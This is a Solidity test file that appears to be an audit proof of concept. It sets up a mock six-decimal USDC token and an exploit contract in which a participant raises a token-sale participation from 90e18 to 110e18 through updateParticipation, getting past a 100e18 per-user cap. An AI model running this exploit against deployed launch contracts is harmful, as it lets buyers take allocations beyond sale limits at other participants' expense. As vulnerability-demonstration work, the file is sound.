// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import {Launch} from "../../src/Launch.sol";
import {
    ParticipationRequest,
    UpdateParticipationRequest,
    LaunchGroupSettings,
    CurrencyConfig,
    LaunchGroupStatus,
    ParticipationInfo
} from "../../src/Types.sol";

contract SixDecimalsToken_191_L06_r4 {
    string public constant name = "USDC6";
    string public constant symbol = "USDC6";
    uint8 public constant decimals = 6;

    mapping(address => uint256) internal _balances;
    mapping(address => mapping(address => uint256)) internal _allowances;
    uint256 public totalSupply;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        _balances[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function balanceOf(address account) external view returns (uint256) {
        return _balances[account];
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        _allowances[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = _allowances[from][msg.sender];
        require(allowed >= amount, "allowance");
        _allowances[from][msg.sender] = allowed - amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(_balances[from] >= amount, "balance");
        _balances[from] -= amount;
        _balances[to] += amount;
        emit Transfer(from, to, amount);
    }
}

contract Exploit_191_L06_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        SixDecimalsToken_191_L06_r4 usdc = new SixDecimalsToken_191_L06_r4();
        bytes32 groupId = keccak256("group6");
        _createGroup(groupId, address(usdc));

        address attacker = address(0xA11CE);
        _attacker(attacker);

        usdc.mint(attacker, 1000e6);
        vm.startPrank(attacker);
        usdc.approve(address(launch), type(uint256).max);
        vm.stopPrank();

        bytes32 partId1 = keccak256("part1");
        bytes32 userId = keccak256("user1");
        _participate(groupId, partId1, userId, attacker, 90e18, address(usdc));

        bytes32 partId2 = keccak256("part2");
        bytes memory data = _updateCalldata(groupId, partId1, partId2, userId, attacker, 110e18, address(usdc));

        vm.startPrank(attacker);
        bool ok = _bypass("updateParticipation exceeding maxTokenAmountPerUser", address(launch), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        ParticipationInfo memory info = launch.getParticipationInfo(partId2);
        assertGt(info.tokenAmount, 100e18, "max not bypassed");
    }

    function _createGroup(bytes32 groupId, address currencyAddr) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 2e6, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: 100e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, currencyAddr, cfg, settings);
        vm.stopPrank();
    }

    function _participate(
        bytes32 groupId,
        bytes32 partId,
        bytes32 userId,
        address user,
        uint256 tokenAmount,
        address currencyAddr
    ) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: currencyAddr,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateCalldata(
        bytes32 groupId,
        bytes32 prevId,
        bytes32 newId,
        bytes32 userId,
        address user,
        uint256 tokenAmount,
        address currencyAddr
    ) private view returns (bytes memory) {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: currencyAddr,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        return abi.encodeWithSelector(Launch.updateParticipation.selector, req, sig);
    }
}
